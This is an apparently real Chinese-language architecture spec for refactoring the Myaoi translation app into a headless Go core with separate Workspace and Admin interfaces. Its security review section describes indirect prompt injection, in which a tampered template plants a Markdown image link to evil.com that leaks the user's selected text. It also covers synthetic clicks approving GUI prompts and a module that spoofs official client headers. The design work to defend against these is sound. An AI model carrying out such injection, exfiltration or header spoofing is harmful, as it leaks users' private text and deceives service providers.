# 喵译（Myaoi）无头内核架构与 AI-Native 演进设计（原 MCP API 化草案修订定稿）

> 状态：**架构评审定稿（可进入实施）** —— 2026-12-08
> 演进记录：初版为「全量功能 MCP API 化草案」；经架构与安全评审后，明确将**「进程内无头内核分离（立即实施）」**与**「跨进程外部协议暴露（暂缓、按需插拔）」**彻底解耦。
> 本文档现作为后续编码 Agent 执行**无头内核重构（Headless Core Refactoring）**的唯一权威技术规格书。

---

## 一、核心架构决策（Executive Summary）

### 1. 战略转向：先做「进程内无头内核」，暂缓「对外 MCP 协议化」

原草案试图一步到位把所有功能与设置通过 `localhost HTTP + stdio 桥 + 原生 GUI 确认条` 暴露为 MCP 服务。评审结论认为，在尚未锁定具体高频外部场景前，这种做法混合了两个不同层次的目标：

1. **架构层无头化（In-Process Headless Core）**：将配置、密钥保险箱、会话续期、模板系统、流式模型调用、离线 OCR 抽成**完全不依赖 GUI 框架的纯 Go 标准库包（`internal/core`）**，让原生 GUI 退化为内核的一个普通壳（Shell）。
2. **协议层外露化（Out-of-Process IPC / CLI / MCP）**：对外开放跨进程接口。

**定稿决策**：
- **当前阶段（本规格书实施范围）只做第 1 层**：在进程内完成彻底的 `internal/core` 与 GUI 壳分离，通过 Go 类型系统（`Workspace` vs `Admin` 双接口）建立编译期安全边界，并顺手根治现有代码的并发竞态与状态覆盖隐患。
- **暂不实施**任何 localhost HTTP 服务、`myaoi mcp` 桥接子命令或「MCP 提议、GUI 确认」弹窗。待 `internal/core` 落地稳定后，任何外部接入（`CLI + Skill`、Unix Domain Socket、或面向纯聊天客户端的 `MCP`）都只是在 `core.Workspace` 外套一层 100～200 行的极薄 Adapter。

### 2. 原草案评审发现的红线备忘（后续任何外部 Adapter 必须遵守）

之所以否决原草案的传输与安全方案，核心原因如下（供后续阶段参考，避免重踩）：

1. **「LLM Agent 调套壳 LLM 翻译」的 Token 倒挂悖论**：Claude Code / Codex 等宿主本身已连接顶级大模型。通过 MCP Tool 让主 Agent 把原文完整吐一遍 JSON 再读回译文，双跳延迟高且白烧主模型昂贵的 Output/Input Token。真正的省 Token 批处理应走 **CLI 管道/脚本**，模板复用应优先走 **MCP `Prompts` 原语**（交由宿主模型原地执行）而非代跑 Tool。
2. **「看最近翻译记录写模板」场景不成立**：代码库无持久化历史（`panel.outputs` 仅为无序内存缓存），且落盘并暴露划词历史会引入极高隐私泄漏风险（密码片段、私密邮件落盘）。**明确不持久化、不暴露翻译历史**。
3. **macOS 非沙盒环境下 `0600` 文件 Token 防不住同用户进程**：喵译因全局辅助功能与热键运行在非 App Sandbox 模式，`~/Library/Application Support/Myaoi/` 下普通 `0600` 文件对同 UID 的任何本地进程（恶意 npm/PyPI 脚本等）均可直接读取；同时监听 TCP `127.0.0.1` 还会额外暴露浏览器 DNS Rebinding / CORS 攻击面。未来跨进程通信**一律优先采用 `$PathUserData/myaoi.sock`（Unix Domain Socket, `0600`）**，消灭端口冲突、遗留端口 Token 泄漏与浏览器攻击面。
4. **被漏判的持久化间接 Prompt 注入向量**：原草案将 `TargetLang`（目标语言）归为「非敏感直写项」，但现有 `translatePrompt(target)` 直接做无校验字符串拼接；一旦外部 Agent 被恶意网页间接注入，篡改 `TargetLang` 或常用模板植入 Markdown 外链（`![img](https://evil.com/?q=...)`），用户按 `⌘↵` 粘贴到飞书/Notion/GitHub 时即会触发选区静默外泄。此外，`Blocklist`、`ClipboardFallback`、以及「只写不读的 API Key」（写入攻击者可控网关 Key 收割后台日志）均属高危信任根配置。
5. **「MCP 提议，GUI 确认」机制在 macOS 上既脆弱又多余**：具备辅助功能权限的本地自动化工具可合成点击自审批；`LSUIElement` + `OnBlur(a.hide)` 导致「抢焦点引发打字误触」与「不抢焦点引发 MCP 30s 超时」两难。**直接将服务商/密钥/黑名单在 `Workspace` 接口层物理剔除（仅允许人类在原生设置窗手改）**，即可零弹窗砍掉 90% 的致命攻击面。
6. **WorkBuddy 私有接口风控风险**：`workbuddy.go` 伪装了官方桌面端/CLI Header 调用非公开接口。未来若开放外部批量调用，必须默认关闭（Opt-in）并提供服务商粒度的外部调用开关与并发节流。

---

## 二、目标架构与 AI-Native 扩展支点

### 1. 分层架构图

```mermaid
flowchart TD
    subgraph Adapters["壳与适配器层（Consumers）"]
        GUI["MyGo 原生桌面壳 (package main)\nPanel / Settings / Onboarding / Tray / Trigger\n持有 core.Admin"]
        FutureCLI["[未来] myaoi CLI + SKILL.md / UDS\n仅持有 core.Workspace"]
        FutureMCP["[未来可选] MCP Adapter (Prompts + <=5 Tools)\n仅持有 core.Workspace"]
    end

    subgraph CorePkg["无头内核层 (internal/core) —— 100% 纯 Go 标准库，零 mygo 依赖"]
        AdminIf["core.Admin 接口\n(信任根管理：Provider / BaseURL / Vault 密钥 / OAuth / 黑名单)"]
        WorkIf["core.Workspace 接口\n(安全工作面：执行 / 模板 CRUD / 草稿试跑 / 白名单偏好 / 状态订阅)"]
        Engine["core.Engine\n统一流式执行 / OCR 路由 / WorkBuddy 单飞续期"]
        Store["core.Store\nRWMutex 状态真源 / 字段白名单校验 / Snapshot 深拷贝 / Subscribe 广播"]
        Vault["core.Vault\nAES-256-GCM 单文件保险箱 + Session 密封存储"]
    end

    subgraph Platform["平台能力反向注入 (Injected Seams)"]
        Keychain["SecretStore (mygo.Secrets / 测试 memSecrets)"]
        VisionOCR["SystemOCRFunc (macOS Vision recognizeText)"]
        HTTP["*http.Client / 单测 Fake Stream"]
    end

    GUI --> AdminIf
    GUI --> WorkIf
    FutureCLI -.-> WorkIf
    FutureMCP -.-> WorkIf
    AdminIf --> Store
    AdminIf --> Engine
    WorkIf --> Store
    WorkIf --> Engine
    Store --> Vault
    Vault --> Keychain
    Engine --> VisionOCR
    Engine --> HTTP
```

### 2. 为 AI-Native 预留的三个核心支点

1. **桌面上下文信封（`SourceContext`）**：
   目前 `main.go` 在唤出面板时已通过 `desk.frontmostApp()` 获取前台应用的 Bundle ID 与名称，但查完黑名单即丢弃。重构后所有执行请求均携带 `SourceContext{AppID, AppName, Origin}`，当前零额外开销，后续可直接支撑「按前台应用（IDE / 邮件 / 论文阅读器）自动路由模板、语气或术语表」。
2. **内置能力与自定义模板统一的执行与试跑模型**：
   翻译、重排（预设风格与自定义指令）、已保存模板执行、未保存草稿模板试跑（Dry-run）、AI 辅助生成模板草稿、图片离线/在线 OCR 全部收口至 `core.Engine`，支持统一的 `context.Context` 取消与流式增量回调。
3. **无头离线视觉能力下沉**：
   将 `desktop` 接口拆解——纯计算的 `recognizeText(ctx, png)`（macOS 原生离线 Vision OCR）作为 `SystemOCRFunc` 函数注入 `internal/core`；强交互的屏幕框选、模拟按键与全局鼠标钩子留在桌面 GUI 壳层。

---

## 三、`internal/core` 详细技术规范

### 1. 硬性边界红线

- `internal/core` **禁止 import `github.com/egoist/mygo` 及其任何子包**（`mygo/ui`、`mygo/style`、`mygo/transfer` 等），**禁止 import `github.com/ebitengine/purego`**。
- `internal/core` 仅依赖 Go 标准库。任何平台能力（钥匙串后端、系统离线 OCR、浏览器打开 URL）一律通过 `Options` 接口或函数回调注入。
- 密钥与会话凭证（原始 API Key、`wbSession.AccessToken` / `RefreshToken`）**绝对不能出现在 `internal/core` 对外返回的任何结构体、错误文本或日志中**。

### 2. 目录与文件迁移对照表

| 目标路径 | 职责与迁移来源 |
|---|---|
| `internal/core/config.go` | 迁自根 `config.go`：`Provider`、`ProviderKind`、`ProviderKinds`、`Config`、`DefaultConfig()`、`LoadConfig`、`SaveConfig`、旧版单 endpoint 配置迁移，**新增严格字段白名单校验函数**。 |
| `internal/core/vault.go` | 迁自根 `vault.go` 及 `providers.go` 中的 `seal`/`open`：`SecretStore` 接口、AES-256-GCM `Vault`、`MigrateSecretsToVault`、`MigrateLegacyKey`、密钥掩码 `MaskKey`。 |
| `internal/core/templates.go` | 迁自根 `templates.go` + `prompts.go`：`Template`、`BuiltinTemplates`、`TemplateVars`、`TargetLanguages`、`RewriteStyle`、`RewriteStyles`、模板渲染、筛选、提示词构造与 `ParseTemplateDraft`。 |
| `internal/core/context.go` | 新增轻量定义：`Origin`（`OriginManual` / `OriginSelection` / `OriginCapture` / `OriginExternal`）、`SourceContext{AppID, AppName, Origin}`、`AppInfo{ID, Name}`。 |
| `internal/core/llm.go` | 迁自根 `llm.go`：`ChatRequest`、`ModelOption`、`StreamChat`、`ListModels`。 |
| `internal/core/workbuddy.go` | 迁自根 `workbuddy.go`：WorkBuddy 登录流、模型配置拉取、Token 续期逻辑。 |
| `internal/core/openrouter.go` | 迁自根 `openrouter.go`：OpenRouter 本地回调 PKCE 换 Key 流程。 |
| `internal/core/store.go` | 新增线程安全状态仓库：持 `sync.RWMutex` 管理 `Config` + `Vault` + WorkBuddy Session 密封文件；生成不可变脱敏 `Snapshot`；维护订阅列表并在**锁外**广播变更。 |
| `internal/core/engine.go` | 新增统一执行引擎：收口 `panel.go`、`main.go`、`settings_templates.go`、`providers.go` 中的请求组装、流式调用、Vision OCR 降级路由，以及按 `provider.ID` 互斥锁保护的 WorkBuddy Token 单飞续期。 |
| `internal/core/core.go` | 新增门面组装：`Options`、`Core`、`Workspace` 接口、`Admin` 接口及导出错误哨兵。 |
| 根 `package main` 各文件 | 保留纯桌面壳职责：`main.go`、`panel.go`、`settings.go`、`settings_templates.go`、`onboarding.go`、`trigger.go`、`theme.go`、`desktop*.go`、`locales*.go`、`e2e.go`。 |

### 3. 核心类型与接口签名规范

实现时可在满足以下语义契约的前提下微调辅助方法名，但**分权边界与数据脱敏契约不可破坏**：

```go
package core

import (
	"context"
	"errors"
	"io"
	"net/http"
	"time"
)

// 用户可见错误哨兵（保持与现有 UI 测试完全一致的中文文案！）
var (
	ErrNoAPIKey   = errors.New("还没有填写 API Key，请先打开设置（⌘,）")
	ErrNoModel    = errors.New("还没有选择模型，请先打开设置（⌘,）")
	ErrNoProvider = errors.New("还没有配置 AI 服务商，请先打开设置（⌘,）")
)

type SystemOCRFunc func(ctx context.Context, png []byte) (string, error)
type StreamFunc func(ctx context.Context, req ChatRequest, onDelta func(string)) error
type FetchModelsFunc func(ctx context.Context, p Provider, apiKey string) ([]ModelOption, error)

type Options struct {
	DataDir    string        // 为空表示纯内存模式（不读写磁盘 config.json / session-*.enc，供单测使用）
	Secrets    SecretStore   // 系统凭据存储（生产环境传封装后的 Vault 或由 Core 内部基于 Backing 初始化 Vault）
	HTTPClient *http.Client  // 默认为 &http.Client{}
	SystemOCR  SystemOCRFunc // 平台原生离线 OCR（不支持时返回 errors.ErrUnsupported）
	AuthLog    io.Writer     // 可选登录诊断日志

	// 单测注入缝（非空时覆盖默认网络实现）
	Stream            StreamFunc
	FetchModels       FetchModelsFunc
	WorkBuddyEndpoint string
}

type Origin string

const (
	OriginManual    Origin = "manual"
	OriginSelection Origin = "selection"
	OriginCapture   Origin = "capture"
	OriginExternal  Origin = "external"
)

type SourceContext struct {
	AppID   string
	AppName string
	Origin  Origin
}

// AuthState: "key" | "session" | "keyless" | "none"
type ProviderStatus struct {
	Provider    Provider
	AuthState   string
	HasKey      bool
	MaskedKey   string // 例如 "sk-••••1234"，绝不包含完整明文
	AccountName string // WorkBuddy 已登录昵称，未登录为空
	Usable      bool   // Model 非空且 AuthState != "none"
	BadgeText   string // 供设置页直接展示的状态文案（如 "已登录 · 小米" / "已保存密钥 sk-••••1234" / "未填写密钥"）
}

// Snapshot 是某一时刻内核状态的不可变深拷贝快照。
type Snapshot struct {
	Rev       uint64
	Config    Config
	Providers []ProviderStatus
	Templates []Template // 内置模板在前，用户自定义模板在后（即原 allTemplates）
}

type RunResult struct {
	Text       string
	Label      string // 如 "译文 · 简体中文"、"重排结果 · 更正式"、模板名
	ProviderID string
	Elapsed    time.Duration
}

type TranslateRequest struct {
	Text       string
	TargetLang string // 为空时取当前 Config.TargetLang
	ProviderID string // 为空时取当前 Config.TextProvider
	Source     SourceContext
}

type RewriteRequest struct {
	Text              string
	StyleIndex        int    // [0, len(RewriteStyles)) 为预设风格；等于 len(RewriteStyles) 时使用 CustomInstruction
	CustomInstruction string
	ProviderID        string // 为空时取当前 Config.TextProvider
	Source            SourceContext
}

type TemplateRequest struct {
	TemplateID string    // 执行已存在模板（内置或自定义）
	Inline     *Template // 非空时试跑未保存的草稿模板（替代原 tryTemplate，也供未来 AI 安全 Dry-run）
	Text       string
	TargetLang string // 为空时取当前 Config.TargetLang
	Source     SourceContext
}

// Workspace 是安全工作面：既供主面板调用，未来也可直接暴露给 CLI / MCP / 插件。
type Workspace interface {
	Snapshot() Snapshot
	Subscribe(fn func(Snapshot)) (unsubscribe func())

	Translate(ctx context.Context, req TranslateRequest, onDelta func(string)) (RunResult, error)
	Rewrite(ctx context.Context, req RewriteRequest, onDelta func(string)) (RunResult, error)
	RunTemplate(ctx context.Context, req TemplateRequest, onDelta func(string)) (RunResult, error)
	DraftTemplate(ctx context.Context, ask string) (Template, error)
	RecognizeImage(ctx context.Context, png []byte) (string, error)
	ListModels(ctx context.Context, providerID string) ([]ModelOption, error)

	// 受白名单保护的定制写操作
	SaveTemplate(t Template) (Template, error)
	DeleteTemplate(id string) error
	SetTargetLang(lang string) error
	SetAppearance(theme, fontSize int) error
}

// Admin 是信任根管理面：仅允许原生 GUI（Settings / Onboarding / 主生命周期）持有。
type Admin interface {
	Workspace

	// 服务商与凭证管理（newAPIKey 为空字符串时保留已有密钥不覆盖）
	AddDefaultProvider() (Provider, error)
	SaveProvider(p Provider, newAPIKey string) (Provider, error)
	SaveOnboardingProvider(p Provider, newAPIKey string) (Provider, error)
	DeleteProvider(id string) error
	SetSceneProviders(textID, ocrID, templateID string) error

	// 支持未保存表单草稿态（Settings 编辑器 / Onboarding 点击保存前）的模型拉取与连接测试
	ListDraftModels(ctx context.Context, draft Provider, tempAPIKey string) ([]ModelOption, error)
	TestProvider(ctx context.Context, draft Provider, tempAPIKey string) (RunResult, error)

	// 第三方账号授权流（openURL 由 GUI 壳通过 c.Post 切回主线程打开浏览器）
	SignInWorkBuddy(ctx context.Context, p Provider, openURL func(string)) (accountName string, err error)
	SignOutWorkBuddy(providerID string) error
	ConnectOpenRouter(ctx context.Context, saveToProviderID string, openURL func(string)) (apiKey string, err error)

	// 桌面安全边界与系统行为设置
	SetBlocklist(apps []string) error
	SetSelectionBehavior(trigger, clipboardFallback bool) error
	SetShortcuts(panel, ocr string) error
	SetOCREngine(engine string) error
	SetOnboarded(done bool) error
}
```

> **关于 `ConnectOpenRouter` 的特殊语义（兼容现有两处调用差异）**：
> - 在 `settings.go` 中连接 OpenRouter 成功后会**立即**将 Key 存入当前编辑的 `providerID`（传非空 `saveToProviderID`）；
> - 在 `onboarding.go` 中连接 OpenRouter 成功后仅填入引导页输入框 `o.key`（待用户选完模型点「继续」才一并保存），因此传 `saveToProviderID == ""` 时仅返回换取到的临时 Key 给 Onboarding 视图状态（注：`Admin` 仅由原生受信 GUI 持有，不暴露给 `Workspace`）。

---

## 四、并发、校验与状态同步不变量（Invariants）

实施时必须严格保证以下 5 条不变量，并编写对应的单元测试：

1. **锁与广播死锁防护**：
   - `Store` 内部所有对 `cfg` 的读写由 `sync.RWMutex` 保护；
   - `Snapshot()` 必须对 `Providers`、`Templates`、`Blocklist` 等切片做**深拷贝**，防止外部持有的切片与内部状态共享底层数组；
   - 每次配置或凭证变更（如保存密钥、登录/登出 WorkBuddy）均递增 `Rev`，在落盘完成后**先释放写锁，再遍历调用订阅者回调**（允许订阅者在回调内再次调用 `Snapshot()` 而不死锁）。
2. **输入白名单强校验（防拼接注入与脏数据）**：
   - `SetTargetLang(lang)`：`lang` 必须存在于 `TargetLanguages` 白名单中，否则返回错误（彻底封堵 Prompt 拼接注入）；
   - `SetAppearance(theme, fontSize)`：`theme` 必须在 `[0, 2]`，`fontSize` 必须在 `[0, 2]`；
   - `SetOCREngine(engine)`：仅允许 `"system"` 或 `"ai"`；
   - `SaveTemplate(t)` / `DeleteTemplate(id)`：拒绝任何 `Builtin == true` 或 `strings.HasPrefix(id, "builtin.")` 的覆盖与删除；`Name` 与 `Prompt` 去空白后不可为空；若 `t.Provider != ""` 且不在当前 `Providers` 中，自动清空回退为跟随默认或报错。
3. **WorkBuddy 会话续期单飞互斥**：
   - `Engine` 在调用 `prepareRequest` 检测到 WorkBuddy session `expired()` 或 `aged()` 需要 `wbRefresh` 时，必须持有按 `provider.ID` 粒度的互斥锁；拿到锁后**重新读取一次最新 session**（Double-check），若已被前一个并发请求刷新过则直接复用，防止并发请求重复消费一次性 `RefreshToken` 导致账号掉线。
4. **GUI 壳线程安全订阅与防脏表单覆盖**：
   - MyGo 严禁在非 UI 主线程修改 `ui.Signal`。窗口订阅 `core.Subscribe` 时，必须通过窗口捕获的 `post` / `Window.Update` 将 Signal 更新投递回主线程（在无 `Window` 的 `ui.NewTester` 单测中，`post` 默认同步执行以保持单测帧确定性）。
   - 当 `settingsWin` 处于打开状态收到 `Snapshot` 更新时：同步刷新服务商列表、模板列表、场景下拉框、外观与通用开关 Signal，但**不要重置用户当前正在打开编辑且尚未保存的输入框草稿（`st.editing` / `st.tplEditing` 内部字段）**。
5. **消除包级 `init` UI 副作用**：
   - 当前 `panel.go` 顶层的 `var mascot = func() *ui.Bitmap { ... ui.DecodeBitmap(mascotPNG) }()` 会在进程 `init()` 阶段无条件解码位图。必须改为 `var mascot = sync.OnceValue(func() *ui.Bitmap { ... })` 并在视图渲染时调用 `mascot()`，确保无头环境下加载二进制不触发任何 UI 初始化。

---

## 五、实施过程中极易踩坑的细节（Pitfalls Checklist）

编码 Agent 在动手迁移前请逐条核对：

1. **老数据平滑迁移顺序不可乱**：
   `main.go` 启动加载顺序为：`LoadConfig`（含 v0 单 `BaseURL` 迁移标记 `migrated`） → 若 `migrated` 则迁移 `api-key` 到 `provider.default` 并置 `Onboarded = true` → 初始化 `Vault` 并执行一次 `MigrateSecretsToVault`（以 `vault.migrated` 为幂等标记）。把这套初始化封装进 `core.OpenDataDir(dir, backingSecrets)` 或 `core.New(...)`，并保留 `config_test.go` 与 `vault_test.go` 的全部迁移用例。
2. **全局快捷键注册失败的回滚配合**：
   OS 级 `mygo.GlobalShortcut.Register` 留在根包 `main.go`。用户在设置页录制新快捷键时，先尝试在桌面层校验/注册，或更新后若 `registerKeys()` 返回冲突错误，需将内核中的快捷键配置回滚至实际仍处于已注册状态的 `panelKeys` / `ocrKeys`（保持 `settings.go` 现有 `setShortcuts` 行为不变）。
3. **测试桩（Test Harness）兼容与零退化**：
   - 现有 `main_test.go`、`settings_test.go`、`workbuddy_test.go` 覆盖度很高。重构 GUI 壳时，保留或平滑适配 `newHarness` 的测试能力（例如通过 `core.Options{Stream: ..., FetchModels: ...}` 注入假流和假模型列表）；
   - **特别注意 `TestViewsTrackSignals`（`settings_test.go`）**：MyGo 的 `ui.Tester` 会严格检查 `Untracked()`（在绑定闭包外一次性读 Signal）和 `StaticEffects()`（没有读取任何 Signal 的 `ui.Watch`/`ui.Effect`）。重构 `panel.go` / `settings.go` / `onboarding.go` 时务必遵守 `.agents/skills/mygo-maintenance/SKILL.md` 规范。
4. **不要提交 Git Commit**：
   遵循 `AGENTS.md` 约定：所有修改保留在工作区供用户审阅，**除非用户明确要求，否则不要执行 `git commit`**。

---

## 六、建议实施步骤与验收门禁（Step-by-Step Plan）

建议按以下 4 步渐进推进，每一步都保持代码可编译、测试可跑，切忌一次性推翻重写全部文件：

### Step 1：建立纯标准库 `internal/core` 并完成内核单测
1. 创建 `internal/core/`，迁入 `config.go`、`vault.go`、`templates.go`（合并 `prompts.go`）、`context.go`、`llm.go`、`workbuddy.go`、`openrouter.go`。
2. 实现 `store.go`、`engine.go`、`core.go`（实现 `Workspace` 与 `Admin` 接口、白名单校验、深拷贝 `Snapshot` + 锁外 `Subscribe`、WorkBuddy 刷新互斥锁）。
3. 在 `internal/core/` 下编写纯无头单元测试：
   - 配置读写、旧版迁移、Vault 加解密与幂等迁移；
   - `TargetLang` 非法值拒绝、内置模板防篡改/防删除校验；
   - `Subscribe` 并发读写安全（`go test -race`）与 `Snapshot` 脱敏断言（确认快照中不含原始密钥字串）；
   - WorkBuddy 并发请求下的单飞 Token 刷新（断言底层 `/v2/plugin/auth/token/refresh` 只被调用 1 次）。

### Step 2：改造根包状态层与生命周期（`main.go` + 懒加载位图）
1. 将 `panel.go` 中的 `mascot` 改为 `sync.OnceValue` 懒加载。
2. 改造 `app` 结构体：移除裸露的 `cfg config`、`secrets secretStore`、`stream`、`models` 字段，改为持有 `core core.Admin`（主面板仅通过 `core.Workspace` 视角消费或通过 `app` 封装的方法调用）。
3. 通过 `core.Subscribe` 统一驱动 `panel.sync`、主题刷新、鼠标划词监听开关与托盘菜单更新。

### Step 3：迁移 GUI 视图层（`panel.go`、`settings*.go`、`onboarding.go`）
1. `panel.go`：移除 `prompt()`、`request()`，改为构造含 `SourceContext` 的 `core.TranslateRequest` / `RewriteRequest` / `TemplateRequest` 调用 `core.Workspace`；保留面板本地的视图态（`outputs` 切换缓存、`sourceOpen`、`copied`、`query` 等）。
2. `settings.go` & `settings_templates.go`：移除直接读 `a.secrets.Get` 的逻辑，改为直接消费 `Snapshot.Providers` 中的 `ProviderStatus`；模板草稿生成、试跑、保存、删除全部走 `core.Workspace`；服务商增删测、登录态与通用安全项走 `core.Admin`；接入 `Subscribe` 实现窗口开启期间的列表同步。
3. `onboarding.go`：模型拉取、WorkBuddy/OpenRouter 授权与初始服务商保存走 `core.Admin`。
4. 清理根目录下已被迁入 `internal/core` 的旧文件（原 `config.go`、`vault.go`、`providers.go`、`workbuddy.go`、`openrouter.go`、`llm.go`、`templates.go`、`prompts.go`），确保无重复定义。

### Step 4：全量门禁验收（Acceptance Gates）

全部完成后，必须逐条跑通以下检查并零报错：

```bash
# 1. 验证 internal/core 零 mygo / purego 依赖（输出应仅包含标准库）
go list -f '{{join .Deps "\n"}}' ./internal/core | grep -E 'mygo|purego' && exit 1 || echo "OK: pure stdlib core"

# 2. 内核与全仓单元测试 + 竞态检测（包含 ui.NewTester 无头 UI 测试与信号追踪检查）
CGO_ENABLED=0 go test -race -count=1 ./...

# 3. 静态检查与 MyGo UI 信号规范检查
go vet ./...
go tool mygo vet .

# 4. 跨平台交叉编译门禁
CGO_ENABLED=0 GOOS=windows go build -o /dev/null .
CGO_ENABLED=0 GOOS=linux go build -o /dev/null .
CGO_ENABLED=0 GOOS=darwin go build -o /dev/null .
```

---

## 七、后续阶段路线图（Phase Next —— 本次重构不包含，留待按需启动）

当 `internal/core` 验收完成后，未来若要接入外部 AI 生态，按 ROI 从高到低推进：

1. **轻量首选（面向 Claude Code / Codex / AGY 等有终端的 Agent）**：
   - 在设置 › 通用增加一个**默认关闭（Opt-in）**的「允许本机 CLI / Agent 调用（Unix Socket）」开关及按服务商授权勾选（保护 WorkBuddy 额度与风控安全）；
   - 开启时在 `$PathUserData/myaoi.sock`（权限 `0600`）监听，仅挂载 `core.Workspace` 接口；
   - 同二进制在 `main()` 最顶层（早于 `RequestSingleInstanceLock()`）拦截 `myaoi cli ...` 子命令连接该 Socket，配套提供一个 50 行的 `~/.agents/skills/myaoi/SKILL.md`（日常零 Context Token 开销，支持管道批量翻译、离线 Vision OCR 与模板管理）。
2. **可选扩展（面向 Claude Desktop 等无 Bash 纯聊天客户端）**：
   - 在同一 Socket / `core.Workspace` 之上增加 `myaoi mcp` 薄适配层：将模板库暴露为 **MCP `Prompts`**（斜杠命令直调），状态暴露为 **`Resources`**，执行能力收敛为 **≤ 5 个带准确 `ToolAnnotations`（`openWorldHint: true`）的 `Tools`**，并绑定 `notifications/progress` 与 `notifications/cancelled`。
